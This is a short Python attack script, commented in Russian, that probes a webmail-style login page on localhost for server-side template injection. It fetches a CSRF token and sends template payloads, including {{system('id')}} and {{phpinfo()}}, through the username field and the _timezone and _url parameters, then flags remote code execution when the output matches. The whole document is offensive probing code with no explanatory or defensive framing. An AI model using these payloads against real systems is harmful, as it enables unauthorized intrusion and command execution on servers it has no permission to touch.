#!/usr/bin/env python3
import requests
import re

TARGET = "http://localhost:8080"

def get_csrf():
    r = requests.get(TARGET)
    match = re.search(r'name="_token" value="([^"]+)"', r.text)
    return match.group(1) if match else None

print("[*] Тест SSTI (Server-Side Template Injection)...")

s = requests.Session()
token = get_csrf()

# Payload который нашли ранее
payloads = [
    "{{7*7}}",
    "${7*7}",
    "{{system('id')}}",
    "${system('id')}",
    "{{phpinfo()}}",
]

for payload in payloads:
    print(f"\n[*] Testing: {payload}")
    
    token = get_csrf()
    data = {
        "_token": token,
        "_task": "login",
        "_action": "login",
        "_user": payload,
        "_pass": "test",
    }
    
    r = s.post(f"{TARGET}/?_task=login", data=data)
    
    # Проверяем отражается ли payload
    if payload in r.text:
        print(f"  [+] Отражается в ответе")
        
        # Проверяем вычислился ли
        if "49" in r.text and payload == "{{7*7}}":
            print(f"  [!!!] SSTI НАЙДЕН! {{7*7}} = 49")
        elif "uid=" in r.text:
            print(f"  [!!!] RCE! system() выполнен!")
        elif "phpinfo" in r.text.lower():
            print(f"  [!!!] RCE! phpinfo() выполнен!")
    else:
        print(f"  [+] Экранируется")

# Тест через другие параметры
print("\n\n[*] Тест SSTI через другие параметры...")

test_params = [
    ("_timezone", "{{7*7}}"),
    ("_url", "{{7*7}}"),
]

for param, payload in test_params:
    token = get_csrf()
    r = s.get(f"{TARGET}/?_task=login&{param}={payload}")
    
    if "49" in r.text:
        print(f"[!!!] SSTI через {param}!")

